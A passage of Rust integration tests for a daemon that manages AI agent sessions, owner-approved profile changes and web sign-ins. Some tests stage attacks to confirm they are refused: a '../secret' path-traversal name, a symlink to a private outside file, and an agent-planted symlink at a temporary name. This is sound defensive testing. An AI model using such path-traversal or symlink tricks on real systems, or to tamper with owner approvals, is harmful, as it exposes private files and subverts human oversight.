    assert_eq!(v["more"], false);
    let v = r.ok("cmd.list", json!({"session": s1})).await;
    assert_eq!(v["commands"].as_array().unwrap().len(), 1);
    assert_eq!(v["commands"][0]["id"], made[0].as_str());
    let v = r
        .ok(
            "cmd.list",
            json!({"kinds": ["session.*"], "statuses": ["suggested"]}),
        )
        .await;
    assert_eq!(v["commands"].as_array().unwrap().len(), 3);
    let v = r.ok("cmd.list", json!({"kinds": ["ack"]})).await;
    assert!(v["commands"]
        .as_array()
        .unwrap()
        .iter()
        .all(|c| c["kind"] == "ack"));
    let v = r.ok("cmd.list", json!({"limit": 2})).await;
    assert_eq!(v["commands"].as_array().unwrap().len(), 2);
    assert_eq!(v["more"], true);
    for bad in [
        json!({"limit": 0}),
        json!({"limit": 201}),
        json!({"statuses": ["waiting"]}),
        json!({"kinds": ["nonsense"]}),
        json!({"kind": ["ack"]}),
    ] {
        let e = r.rpc("cmd.list", bad.clone()).await;
        assert_eq!(e["error"]["code"], "bad_request", "{bad}: {e}");
    }

    // Plans with counts for every state and the startable items.
    let item_a = r
        .write(|tx| {
            tx.create_plan(
                NewPlan::new("demo", "Demo plan"),
                EventDraft::new(herd_protocol::EventKind::PlanRegistered),
            )?;
            let a = tx.create_item(NewItem::new("demo", "a", herd_protocol::DoneRule::Manual))?;
            tx.create_item(NewItem::new("demo", "b", herd_protocol::DoneRule::Manual))?;
            Ok(a.id)
        })
        .await;
    let b = r.ok("board.get", json!({})).await;
    let plan = b["plans"]
        .as_array()
        .unwrap()
        .iter()
        .find(|p| p["id"] == "demo")
        .unwrap_or_else(|| panic!("plan demo: {b}"));
    assert_eq!(plan["id"], "demo");
    assert_eq!(plan["title"], "Demo plan");
    assert_eq!(plan["state"], "active");
    assert_eq!(plan["planner"], Value::Null);
    let counts: BTreeMap<String, u64> = serde_json::from_value(plan["counts"].clone()).unwrap();
    assert_eq!(counts.len(), herd_protocol::ItemState::ALL.len());
    assert_eq!(counts.values().sum::<u64>(), 2);
    assert_eq!(plan["startable"].as_array().unwrap().len(), 2, "{plan}");
    for empty in ["safe_to_close", "stale"] {
        assert_eq!(b["sections"][empty], json!([]), "{empty}");
    }
    assert_eq!(b["orphans"], json!([]));

    // The filters the page does not use yet: sessions.list {plan} lists only that
    // plan's rows, cmd.list {item} only that item's commands.
    let in_plan = bound(&r, Some(Role::Worker), "w1:p5", false, |s| {
        s.plan_id = Some("demo".into());
    })
    .await;
    let v = r.ok("sessions.list", json!({"plan": "demo"})).await;
    let ids: Vec<&str> = v["sessions"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| s["id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, vec![in_plan.as_str()], "{v}");
    let v = r.ok("sessions.list", json!({"plan": "other"})).await;
    assert_eq!(v["sessions"], json!([]), "{v}");
    let on_item = command_id();
    let (id2, it2) = (on_item.clone(), item_a.clone());
    r.write(move |tx| {
        let mut subject = Subject::plan("demo");
        subject.item = Some(it2);
        tx.submit_command(
            NewCommand::new(id2, CommandKind::SessionStart, Decided::Suggested)
                .subject(subject)
                .level(Level::Click)
                .expires_at(now_ms() + 600_000)
                .reason("test"),
        )
        .map(drop)
    })
    .await;
    let v = r.ok("cmd.list", json!({"item": item_a})).await;
    let ids: Vec<&str> = v["commands"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c["id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, vec![on_item.as_str()], "{v}");

    // policy.show says why herd is paused, from the pause event, and nothing once resumed.
    r.write(|tx| tx.set_pause(true, Some("lunch break")).map(drop))
        .await;
    let v = r.ok("policy.show", json!({})).await;
    assert_eq!(v["paused"], true, "{v}");
    assert_eq!(v["pause_reason"], "lunch break", "{v}");
    r.write(|tx| tx.set_pause(false, None).map(drop)).await;
    let v = r.ok("policy.show", json!({})).await;
    assert_eq!(v["paused"], false, "{v}");
    assert!(v.get("pause_reason").is_none(), "{v}");
    r.write(|tx| tx.set_pause(true, None).map(drop)).await;
    let v = r.ok("policy.show", json!({})).await;
    assert!(
        v.get("pause_reason").is_none(),
        "a pause without a reason: {v}"
    );
    r.shutdown().await;
}

async fn pending_ack(r: &mut Rig) -> String {
    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        let show = r.ok("policy.show", json!({})).await;
        if let Some(id) = show["pending"]
            .as_array()
            .and_then(|p| p.iter().find_map(|x| x["command"].as_str()))
        {
            return id.to_string();
        }
        assert!(Instant::now() < deadline, "no pending ack: {show}");
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

fn file<'a>(v: &'a Value, name: &str) -> &'a Value {
    v["files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["file"] == name)
        .unwrap_or_else(|| panic!("{name} in {v}"))
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn g5_ack_diff_shows_each_file_and_says_when_it_changed_again() {
    let mut r = Rig::start().await;
    // The first ack lists every file, none acknowledged yet.
    let first = pending_ack(&mut r).await;
    let v = r.ok("ack.diff", json!({"id": first})).await;
    assert_eq!(v["status"], "suggested");
    assert_eq!(v["matches"], true, "{v}");
    let pol = file(&v, "policy.toml");
    assert_eq!(pol["class"], "direction");
    assert_eq!(pol["matches"], true);
    assert_eq!(pol["acked_hash"], Value::Null);
    assert_eq!(pol["listed_hash"], pol["live_hash"]);
    assert_eq!(
        pol["summary"][0],
        "a new file: nothing of it was acknowledged before"
    );
    assert!(pol["diff"]
        .as_str()
        .unwrap()
        .starts_with("--- /dev/null\n+++ profile/policy.toml\n@@ -0,0 +1,"));
    assert_eq!(file(&v, "profile.toml")["class"], "guarded");
    assert!(file(&v, "rules.toml")["argv"].is_array());
    // Approve it, then raise a level: a new ack with a diff and a sentence for the change.
    let a = r.ok("cmd.approve", json!({"id": first})).await;
    assert_eq!(a["command"]["status"], "done", "{a}");
    let live = r.home.home.profile_dir().join("policy.toml");
    let text = std::fs::read_to_string(&live).unwrap();
    let raised = text.replace("\"nudge.ci\" = \"suggest\"", "\"nudge.ci\" = \"click\"");
    assert_ne!(raised, text, "the example sets nudge.ci to suggest: {text}");
    std::fs::write(&live, &raised).unwrap();
    let second = pending_ack(&mut r).await;
    assert_ne!(second, first);
    let v = r.ok("ack.diff", json!({"id": second})).await;
    let pol = file(&v, "policy.toml");
    assert_eq!(pol["matches"], true);
    assert!(pol["acked_hash"].is_string());
    assert!(
        pol["summary"]
            .as_array()
            .unwrap()
            .contains(&json!("raises nudge.ci from suggest to click")),
        "{pol}"
    );
    let d = pol["diff"].as_str().unwrap();
    assert!(
        d.starts_with("--- acked/policy.toml\n+++ profile/policy.toml\n@@ "),
        "{d}"
    );
    assert!(
        d.contains("\n-\"nudge.ci\" = \"suggest\"\n+\"nudge.ci\" = \"click\"\n"),
        "{d}"
    );
    // The file changes again before the owner approves: the ack shown no longer matches.
    std::fs::write(
        &live,
        raised.replace("\"nudge.ci\" = \"click\"", "\"nudge.ci\" = \"auto\""),
    )
    .unwrap();
    let v = r.ok("ack.diff", json!({"id": second})).await;
    assert_eq!(file(&v, "policy.toml")["matches"], false, "{v}");
    assert_eq!(v["matches"], false);
    // Names come from the stored ack only, and must stay under profile/ and state/acked/.
    let scratch = herd_testkit::test_dir();
    let outside = scratch.path().join("outside.txt");
    std::fs::write(&outside, "the owner's private file\n").unwrap();
    let tdir = r.home.home.profile_dir().join("templates");
    std::os::unix::fs::symlink(&outside, tdir.join("evil.txt")).unwrap();
    std::fs::write(tdir.join("big.txt"), "x".repeat(300 * 1024)).unwrap();
    let id = command_id();
    let hash = format!("sha256:{}", "0".repeat(64));
    let params = json!({"files": [
        {"file": "../secret", "content_hash": hash},
        {"file": "templates/evil.txt", "content_hash": hash},
        {"file": "templates/big.txt", "content_hash": hash},
    ]});
    let cid = id.clone();
    r.write(move |tx| {
        tx.submit_command(NewCommand::new(cid, CommandKind::Ack, Decided::Suggested).params(params))
            .map(drop)
    })
    .await;
    let v = r.ok("ack.diff", json!({"id": id})).await;
    assert_eq!(v["matches"], false);
    let f = file(&v, "../secret");
    assert!(
        f["error"].as_str().unwrap().contains("not a profile file"),
        "{f}"
    );
    assert_eq!(f["diff"], Value::Null);
    let f = file(&v, "templates/evil.txt");
    assert!(f["error"].as_str().unwrap().contains("outside"), "{f}");
    assert!(!v.to_string().contains("private file"), "{v}");
    let f = file(&v, "templates/big.txt");
    assert!(f["error"].as_str().unwrap().contains("256 KiB"), "{f}");
    assert_eq!(f["diff"], Value::Null);
    assert_eq!(f["matches"], false);
    // Not an ack, or no such command.
    let close = command_id();
    let c2 = close.clone();
    r.write(move |tx| {
        tx.submit_command(
            NewCommand::new(c2, CommandKind::SessionClose, Decided::Suggested)
                .level(Level::Click)
                .expires_at(now_ms() + 600_000),
        )
        .map(drop)
    })
    .await;
    let e = r.rpc("ack.diff", json!({"id": close})).await;
    assert_eq!(e["error"]["code"], "bad_request", "{e}");
    let e = r.rpc("ack.diff", json!({"id": command_id()})).await;
    assert_eq!(e["error"]["code"], "not_found", "{e}");
    r.shutdown().await;
}

// ----------------------------------------------- the web sign-in outlives a restart

/// A port free on both loopbacks now, for a herdd that must keep its port across a restart.
fn free_port() -> u16 {
    loop {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = l.local_addr().unwrap().port();
        if std::net::TcpListener::bind(("::1", port)).is_ok() {
            return port;
        }
    }
}

/// `{"error":{"code":"unauthorized"}}` from `/api/rpc`, as the board reads a sign-in that ended.
fn signed_out(v: &Value, what: &str) {
    assert_eq!(v["error"]["code"], "unauthorized", "{what}: {v}");
}

async fn owner_rpc(o: &Arc<WebOwner>, method: &'static str) -> Value {
    let o = o.clone();
    blocking(move || o.rpc(method, json!({}))).await
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn d17_a_web_sign_in_survives_a_restart_until_it_expires_or_is_signed_out() {
    use std::os::unix::fs::PermissionsExt;
    let port = free_port();
    let mut r = Rig::try_start(port).await.expect("herdd starts");
    let o = r.owner().await;
    let file = r.home.home.state_dir().join("web-sessions.json");
    let cookie_value = o.cookie().split_once('=').unwrap().1.to_string();
    // Kept by hash only, mode 0600: the file holds nothing to sign in with.
    let text = std::fs::read_to_string(&file).unwrap();
    assert_eq!(
        std::fs::metadata(&file).unwrap().permissions().mode() & 0o777,
        0o600
    );
    assert!(!text.contains(&cookie_value), "{text}");
    assert!(!text.contains(o.write_token()), "{text}");
    assert!(text.contains(&sha(cookie_value.as_bytes())), "{text}");
    assert!(text.contains(&sha(o.write_token().as_bytes())), "{text}");

    // 1. A restart keeps the sign-in: the same cookie and token work for calls and events.
    r.restart().await;
    assert_eq!(r.addr().port(), port);
    let v = owner_rpc(&o, "hello").await;
    assert!(v.get("result").is_some(), "after a restart: {v}");
    let o2 = o.clone();
    let st = blocking(move || o2.sse("").status).await;
    assert_eq!(st, 200, "the event stream after a restart");
    // The token alone still never buys anything: a wrong token with the cookie is refused.
    let addr = r.addr();
    let cookie = o.cookie().to_string();
    let wrong = blocking(move || {
        let origin = format!("http://{addr}");
        let host = addr.to_string();
        let h = [
            ("Host", host.as_str()),
            ("Origin", origin.as_str()),
            ("Cookie", cookie.as_str()),
            ("Content-Type", "application/json"),
            ("X-Herd-Token", "0000"),
        ];
        http_request(
            addr,
            "POST",
            "/api/rpc",
            &h,
            br#"{"id":"1","method":"hello","params":{}}"#,
        )
        .unwrap()
    })
    .await;
    assert_eq!(wrong.status, 401, "{wrong:?}");

    // 2. `herd web signout` ends it at once, and a restart does not bring it back.
    let v = r.socket("web.signout", json!({})).await;
    assert_eq!(v["result"]["ended"], 1, "{v}");
    signed_out(&owner_rpc(&o, "hello").await, "after web.signout");
    r.restart().await;
    signed_out(
        &owner_rpc(&o, "hello").await,
        "after web.signout and a restart",
    );
    assert!(!std::fs::read_to_string(&file).unwrap().contains("sha256:"));

    // 3. A sign-in past its `session_days` is refused after a restart.
    r.owner = None;
    let o = r.owner().await;
    assert!(owner_rpc(&o, "hello").await.get("result").is_some());
    r.shutdown().await;
    let mut saved: Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
    for s in saved["sessions"].as_array_mut().unwrap() {
        s["expires_at"] = json!(now_ms() - 1);
    }
    std::fs::write(&file, saved.to_string()).unwrap();
    r.restart().await;
    signed_out(
        &owner_rpc(&o, "hello").await,
        "an expired sign-in after a restart",
    );

    // 4. A sessions file other users could change is not trusted: the owner is signed out.
    r.owner = None;
    let o = r.owner().await;
    assert!(owner_rpc(&o, "hello").await.get("result").is_some());
    r.shutdown().await;
    std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o644)).unwrap();
    r.restart().await;
    signed_out(
        &owner_rpc(&o, "hello").await,
        "a sessions file with mode 0644",
    );
    // herdd writes it 0600 again at the next sign-in.
    r.owner = None;
    let o = r.owner().await;
    assert!(owner_rpc(&o, "hello").await.get("result").is_some());
    assert_eq!(
        std::fs::metadata(&file).unwrap().permissions().mode() & 0o777,
        0o600
    );

    // 5. web.signout is served on the socket only.
    let v = owner_rpc(&o, "web.signout").await;
    assert_eq!(v["error"]["code"], "bad_request", "{v}");
    assert!(owner_rpc(&o, "hello").await.get("result").is_some());
    r.shutdown().await;
}

// ------------------------------------------------------------- approving with changes

fn sha(b: &[u8]) -> String {
    herd_profile::ack::content_hash(b)
}

/// Every file under `profile/`, `state/acked/` and `state/agent-versions/` with its hash:
/// "nothing written" is this map unchanged.
fn snapshot(home: &herd_protocol::Home) -> BTreeMap<String, String> {
    fn walk(root: &Path, dir: &Path, out: &mut BTreeMap<String, String>) {
        let Ok(rd) = std::fs::read_dir(dir) else {
            return;
        };
        for e in rd {
            let p = e.unwrap().path();
            if p.is_dir() {
                walk(root, &p, out);
            } else {
                let rel = p.strip_prefix(root).unwrap().to_string_lossy().into_owned();
                out.insert(rel, sha(&std::fs::read(&p).unwrap()));
            }
        }
    }
    let mut out = BTreeMap::new();
    walk(&home.root(), &home.profile_dir(), &mut out);
    walk(&home.root(), &home.acked_dir(), &mut out);
    walk(&home.root(), &home.agent_versions_dir(), &mut out);
    out
}

/// The open ack that lists exactly `files`, each with its live hash.
async fn ack_listing(r: &mut Rig, files: &[&str]) -> String {
    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        let id = pending_ack(r).await;
        let v = r.ok("ack.diff", json!({"id": id})).await;
        let listed: Vec<&str> = v["files"]
            .as_array()
            .unwrap()
            .iter()
            .map(|f| f["file"].as_str().unwrap())
            .collect();
        if v["matches"] == true && listed == files {
            return id;
        }
        assert!(Instant::now() < deadline, "no ack listing {files:?}: {v}");
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

async fn notices(r: &mut Rig) -> Vec<String> {
    let v = r
        .ok(
            "events.read",
            json!({"since": "0", "kinds": ["notice.raised"], "limit": 1000}),
        )
        .await;
    v["events"]
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["payload"]["text"].as_str().unwrap_or("").to_string())
        .collect()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r68_the_owner_approves_with_changes_and_the_agents_version_is_kept() {
    let mut r = Rig::start().await;
    let home = r.home.home.clone();
    let first = pending_ack(&mut r).await;
    let a = r.ok("cmd.approve", json!({"id": first})).await;
    assert_eq!(a["command"]["status"], "done", "{a}");
    // An agent raises two levels and changes two nudges.
    let pdir = home.profile_dir();
    let original = std::fs::read_to_string(pdir.join("policy.toml")).unwrap();
    let agent = original
        .replace("\"nudge.ci\" = \"suggest\"", "\"nudge.ci\" = \"click\"")
        .replace(
            "\"nudge.conflict\" = \"suggest\"",
            "\"nudge.conflict\" = \"click\"",
        );
    assert_eq!(
        agent.matches("= \"click\"").count(),
        original.matches("= \"click\"").count() + 2,
        "{original}"
    );
    let ci = "templates/nudges/ci.txt";
    let conflict = "templates/nudges/conflict.txt";
    std::fs::write(
        pdir.join(ci),
        "CI is red on {pr}. Run: herd item threads {item}\n",
    )
    .unwrap();
    std::fs::write(pdir.join(conflict), "{pr} has a conflict. Rebase {item}.\n").unwrap();
    std::fs::write(pdir.join("policy.toml"), &agent).unwrap();
    let second = ack_listing(&mut r, &["policy.toml", ci, conflict]).await;
    let agent_hash = sha(agent.as_bytes());

    // ack.file: the live text of a listed file, for the web app only.
    let f = r
        .ok("ack.file", json!({"id": second, "file": "policy.toml"}))
        .await;
    assert_eq!(f["content"], agent, "{f}");
    assert_eq!(f["live_hash"], agent_hash);
    assert_eq!(f["listed_hash"], agent_hash);
    assert_eq!(f["matches"], true);
    let e = r
        .rpc("ack.file", json!({"id": second, "file": "profile.toml"}))
        .await;
    assert_eq!(e["error"]["detail"]["reason"], "not_listed", "{e}");
    let e = r
        .socket("ack.file", json!({"id": second, "file": "policy.toml"}))
        .await;
    assert_eq!(e["error"]["code"], "bad_request", "{e}");

    // Every refusal writes nothing and leaves the ack open.
    let before = snapshot(&home);
    let dropped = agent.replace("\"nudge.ci\" = \"click\"", "\"nudge.ci\" = \"suggest\"");
    let edit = |file: &str, base: &str, content: &str| json!({"file": file, "base_hash": base, "content": content});
    let good = edit("policy.toml", &agent_hash, &dropped);
    let refusals = [
        (
            json!({"id": second, "edits": [good.clone()]}),
            "precondition",
            "confirm",
        ),
        (
            json!({"id": second, "edits": [], "confirm": true}),
            "bad_request",
            "",
        ),
        (
            json!({"id": second, "edits": [edit("profile.toml", &agent_hash, "schema = 0\n")], "confirm": true}),
            "bad_request",
            "not_listed",
        ),
        (
            json!({"id": second, "edits": [edit("policy.toml", &sha(b"older"), &dropped)], "confirm": true}),
            "precondition",
            "changed",
        ),
        (
            json!({"id": second, "edits": [good.clone(), good.clone()], "confirm": true}),
            "bad_request",
            "",
        ),
        (
            json!({"id": second, "edits": [good.clone(), edit(ci, &sha(std::fs::read(pdir.join(ci)).unwrap().as_slice()), "See {secret}\n")], "confirm": true}),
            "bad_request",
            "invalid",
        ),
    ];
    for (params, code, reason) in refusals {
        let e = r.rpc("ack.approve_edited", params.clone()).await;
        assert_eq!(e["error"]["code"], code, "{params}: {e}");
        if !reason.is_empty() {
            assert_eq!(e["error"]["detail"]["reason"], reason, "{params}: {e}");
        }
        assert_eq!(snapshot(&home), before, "{params} wrote something");
    }
    // Invalid TOML: the file, the line and the parser's message.
    let lines: Vec<&str> = dropped.lines().collect();
    let at = lines
        .iter()
        .position(|l| l.starts_with("\"nudge.report\""))
        .unwrap();
    let broken = dropped.replace(lines[at], "\"nudge.report\" = \"suggest");
    let e = r
        .rpc(
            "ack.approve_edited",
            json!({"id": second, "edits": [edit("policy.toml", &agent_hash, &broken)], "confirm": true}),
        )
        .await;
    assert_eq!(e["error"]["detail"]["reason"], "invalid", "{e}");
    assert_eq!(e["error"]["detail"]["file"], "policy.toml");
    assert_eq!(e["error"]["detail"]["line"], at as u64 + 1, "{e}");
    assert_eq!(
        e["error"]["detail"]["errors"][0]["line"],
        at as u64 + 1,
        "{e}"
    );
    let msg = e["error"]["message"].as_str().unwrap();
    assert!(
        msg.starts_with(&format!("policy.toml line {}: ", at + 1)),
        "{msg}"
    );
    // Callers other than the owner on the web.
    let e = r
        .socket(
            "ack.approve_edited",
            json!({"id": second, "edits": [good.clone()], "confirm": true}),
        )
        .await;
    assert_eq!(e["error"]["code"], "owner_required", "{e}");
    assert_eq!(snapshot(&home), before);
    let still = r.ok("cmd.get", json!({"id": second})).await;
    assert_eq!(still["command"]["status"], "suggested");

    // An ack whose other file no longer has its listed hash: the edit is approved, the stale
    // file is not installed.
    let stale = command_id();
    let params = json!({"files": [
        {"file": "policy.toml", "content_hash": agent_hash},
        {"file": conflict, "content_hash": sha(b"an older copy")},
    ]});
    let sid = stale.clone();
    r.write(move |tx| {
        tx.submit_command(NewCommand::new(sid, CommandKind::Ack, Decided::Suggested).params(params))
            .map(drop)
    })
    .await;
    let acked_conflict = std::fs::read(home.acked_dir().join(conflict)).unwrap();
    let v = r
        .ok(
            "ack.approve_edited",
            json!({"id": stale, "edits": [good.clone()], "confirm": true}),
        )
        .await;
    let c = &v["command"];
    assert_eq!(c["status"], "done", "{v}");
    let owner_hash = sha(dropped.as_bytes());
    // The live file and the acknowledged copy are the owner's.
    assert_eq!(
        std::fs::read_to_string(pdir.join("policy.toml")).unwrap(),
        dropped
    );
    assert_eq!(
        std::fs::read_to_string(home.acked_dir().join("policy.toml")).unwrap(),
        dropped
    );
    assert_eq!(
        std::fs::read(home.acked_dir().join(conflict)).unwrap(),
        acked_conflict,
        "a stale file is not installed"
    );
    assert_eq!(c["result"]["installed"], json!([]), "{c}");
    // The record: which file, both hashes, and the agent's version kept.
    let ed = &c["result"]["edited"][0];
    assert_eq!(ed["file"], "policy.toml");
    assert_eq!(ed["agent_hash"], agent_hash);
    assert_eq!(ed["owner_hash"], owner_hash);
    let kept = home.root().join(ed["agent_copy"].as_str().unwrap());
    assert_eq!(
        std::fs::read_to_string(&kept).unwrap(),
        agent,
        "the agent's version is kept"
    );
    assert!(kept.starts_with(home.agent_versions_dir()));
    // The acknowledgement points at the owner's policy.loosened on the web with the
    // owner's hash, so the check accepts it and raises no notice.
    let (row, ev) = r
        .d()
        .store()
        .read(|v| {
            let row = v.policy("ack:policy.toml")?.unwrap();
            let ev = v.event_at(row.cause_seq)?.unwrap();
            Ok::<_, herd_store::Error>((row, ev))
        })
        .await
        .unwrap();
    assert_eq!(row.value, owner_hash);
    assert_eq!(
        (
            ev.kind.as_str(),
            ev.actor_kind.as_str(),
            ev.channel.as_str()
        ),
        ("policy.loosened", "owner", "web")
    );
    let detail = ev.payload.to_value()["detail"].clone();
    assert_eq!(detail["content_hash"], owner_hash);
    assert_eq!(detail["edited"], true);
    assert_eq!(detail["agent_hash"], agent_hash);
    let n = notices(&mut r).await;
    assert!(
        !n.iter()
            .any(|t| t.contains("not one the owner acknowledged")),
        "{n:?}"
    );
    // I4: the owner's own approve records its `policy.loosened` (above) and
    // raises no notice.
    assert!(
        !n.iter()
            .any(|t| t.starts_with("profile files acknowledged")),
        "{n:?}"
    );

    // herdd's own ack: a template edit; the unedited file with its listed hash is installed,
    // the one whose live file is no longer the listed copy (policy.toml) is not.
    let ci_live = std::fs::read(pdir.join(ci)).unwrap();
    let ci_owner = "CI failed on {pr}. Run: herd item threads {item}\n";
    let v = r
        .ok(
            "ack.approve_edited",
            json!({"id": second, "edits": [edit(ci, &sha(&ci_live), ci_owner)], "confirm": true}),
        )
        .await;
    assert_eq!(v["command"]["status"], "done", "{v}");
    assert_eq!(
        v["command"]["result"]["installed"],
        json!([{"file": conflict, "content_hash": sha(std::fs::read(pdir.join(conflict)).unwrap().as_slice())}])
    );
    assert_eq!(std::fs::read_to_string(pdir.join(ci)).unwrap(), ci_owner);
    assert_eq!(
        std::fs::read_to_string(home.acked_dir().join(ci)).unwrap(),
        ci_owner
    );
    assert_eq!(
        std::fs::read(home.acked_dir().join(conflict)).unwrap(),
        std::fs::read(pdir.join(conflict)).unwrap()
    );
    assert_eq!(
        std::fs::read_to_string(home.acked_dir().join("policy.toml")).unwrap(),
        dropped
    );
    let n = notices(&mut r).await;
    assert!(
        !n.iter().any(|t| t
            == &format!("profile files acknowledged: {conflict}; with the owner's changes: {ci}")),
        "the owner's own approve raises no notice: {n:?}"
    );
    // Nothing waits any more, and an approved ack takes no second approve with changes.
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        let show = r.ok("policy.show", json!({})).await;
        if show["pending"].as_array().unwrap().is_empty() {
            break;
        }
        assert!(Instant::now() < deadline, "still pending: {show}");
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let e = r
        .rpc(
            "ack.approve_edited",
            json!({"id": second, "edits": [edit(ci, &sha(ci_owner.as_bytes()), ci_owner)], "confirm": true}),
        )
        .await;
    assert_eq!(e["error"]["detail"]["reason"], "state", "{e}");
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r68_an_edit_that_breaks_the_load_of_the_acknowledged_profile_is_refused() {
    let mut r = Rig::start().await;
    let home = r.home.home.clone();
    // The first ack lists every file. The owner edits profile.toml so a role allows a
    // harness no manifest has: the file is fine on its own, the profile would not load.
    let first = pending_ack(&mut r).await;
    let live = std::fs::read(home.profile_dir().join("profile.toml")).unwrap();
    let text = String::from_utf8(live.clone()).unwrap();
    let from = "[roles.planner.allow]\nclaude = \"ask\"\n";
    assert!(text.contains(from), "{text}");
    let edited = text.replace(
        from,
        "[roles.planner.allow]\nclaude = \"ask\"\nnosuch = \"ask\"\n",
    );
    let header = edited
        .lines()
        .position(|l| l == "[roles.planner.allow]")
        .unwrap() as u64
        + 1;
    let before = snapshot(&home);
    let e = r
        .rpc(
            "ack.approve_edited",
            json!({"id": first, "edits": [{"file": "profile.toml", "base_hash": sha(&live), "content": edited}], "confirm": true}),
        )
        .await;
    assert_eq!(e["error"]["code"], "bad_request", "{e}");
    assert_eq!(e["error"]["detail"]["reason"], "invalid", "{e}");
    assert_eq!(e["error"]["detail"]["file"], "profile.toml", "{e}");
    // The line of the key the error names: the role's allow table.
    let line = e["error"]["detail"]["line"].as_u64().unwrap_or(0);
    assert!((header..=header + 2).contains(&line), "{e}");
    assert!(
        e["error"]["message"].as_str().unwrap().contains("nosuch"),
        "{e}"
    );
    assert_eq!(snapshot(&home), before, "a refusal writes nothing");
    let left: Vec<_> = std::fs::read_dir(home.state_dir())
        .unwrap()
        .filter_map(|x| x.ok())
        .filter(|x| x.file_name().to_string_lossy().starts_with(".check"))
        .collect();
    assert!(left.is_empty(), "{left:?}");
    // A valid edit of the same file is approved.
    let fine = text.replace("comments_quiet_min = 5", "comments_quiet_min = 6");
    assert_ne!(fine, text);
    let v = r
        .ok(
            "ack.approve_edited",
            json!({"id": first, "edits": [{"file": "profile.toml", "base_hash": sha(&live), "content": fine}], "confirm": true}),
        )
        .await;
    assert_eq!(v["command"]["status"], "done", "{v}");
    r.shutdown().await;
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r68_a_link_planted_at_the_old_temporary_name_never_redirects_the_owners_copy() {
    use std::os::unix::fs::symlink;
    let mut r = Rig::start().await;
    let home = r.home.home.clone();
    let first = pending_ack(&mut r).await;
    let a = r.ok("cmd.approve", json!({"id": first})).await;
    assert_eq!(a["command"]["status"], "done", "{a}");
    let pdir = home.profile_dir();
    let original = std::fs::read_to_string(pdir.join("policy.toml")).unwrap();
    let agent = original.replace("\"nudge.ci\" = \"suggest\"", "\"nudge.ci\" = \"click\"");
    assert_ne!(agent, original);
    std::fs::write(pdir.join("policy.toml"), &agent).unwrap();
    let id = ack_listing(&mut r, &["policy.toml"]).await;
    // The agent plants a link into state/acked/ at the name herd used to pick for the edit.
    let pid = std::process::id();
    let planted = pdir.join(format!(".policy.toml.{pid}.edit.tmp"));
    symlink(home.acked_dir().join("policy.toml"), &planted).unwrap();
    let v = r
        .ok(
            "ack.approve_edited",
            json!({"id": id, "edits": [{"file": "policy.toml", "base_hash": sha(agent.as_bytes()), "content": original}], "confirm": true}),
        )
        .await;
    assert_eq!(v["command"]["status"], "done", "{v}");
    let m = std::fs::symlink_metadata(pdir.join("policy.toml")).unwrap();
    assert!(m.file_type().is_file(), "the live policy.toml is no link");
    assert_eq!(
        std::fs::read_to_string(pdir.join("policy.toml")).unwrap(),
        original
    );
    assert_eq!(
        std::fs::read_to_string(home.acked_dir().join("policy.toml")).unwrap(),
        original
    );
    std::fs::remove_file(&planted).unwrap();
    // A later write by the agent lands in profile/ only, and waits for its own ack.
    std::fs::write(pdir.join("policy.toml"), &agent).unwrap();
    let again = ack_listing(&mut r, &["policy.toml"]).await;
    assert_ne!(again, id);
    assert_eq!(
        std::fs::read_to_string(home.acked_dir().join("policy.toml")).unwrap(),
        original,
        "the acknowledged copy is untouched by the agent's write"
    );
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn g9_pane_peek_reads_only_panes_herd_started_in_this_herdr_lifetime() {
    let mut r = Rig::start().await;
    // Before the connection: a row of herd's bound in an earlier lifetime.
    let old = bound(&r, Some(Role::Worker), "w1:p4", false, |_| {}).await;
    tokio::time::sleep(Duration::from_millis(5)).await;
    *r.obs.since.lock().unwrap() = Some(now_ms());
    tokio::time::sleep(Duration::from_millis(5)).await;
    let mine = bound(&r, Some(Role::Planner), "w1:p1", false, |_| {}).await;
    let _foreign = bound(&r, None, "w1:p2", false, |_| {}).await;
    let _restored = bound(&r, Some(Role::Worker), "w1:p3", true, |_| {}).await;
    let panes = json!(["w1:p1", "w1:p2", "w1:p3", "w1:p4", "w1:p5"]);
    // herdr not connected: nothing is read.
    let v = r.ok("pane.peek", json!({"panes": panes})).await;
    assert!(
        v["panes"]
            .as_array()
            .unwrap()
            .iter()
            .all(|p| p["text"].is_null()),
        "{v}"
    );
    assert!(r.obs.reads.lock().unwrap().is_empty());
    *r.obs.view.lock().unwrap() = Some(HerdrView::Connected { readonly: false });
    let v = r.ok("pane.peek", json!({"panes": panes})).await;
    let got = v["panes"].as_array().unwrap();
    assert_eq!(got.len(), 5);
    assert_eq!(got[0]["pane"], "w1:p1");
    assert_eq!(got[0]["session"], mine.as_str());
    assert_eq!(
        got[0]["text"], "first\nsecond\nthird in w1:p1",
        "ANSI and controls stripped"
    );
    for p in &got[1..] {
        assert_eq!(p["text"], Value::Null, "{p}");
        assert_eq!(p["session"], Value::Null, "{p}");
    }
    assert_eq!(
        *r.obs.reads.lock().unwrap(),
        vec!["w1:p1".to_string()],
        "herdr was asked about herd's pane only"
    );
    // Within 2 s the same answer comes from the cache; other lines are another read.
    let v = r.ok("pane.peek", json!({"panes": ["w1:p1"]})).await;
    assert_eq!(v["panes"][0]["text"], "first\nsecond\nthird in w1:p1");
    assert_eq!(r.obs.reads.lock().unwrap().len(), 1);
    let v = r
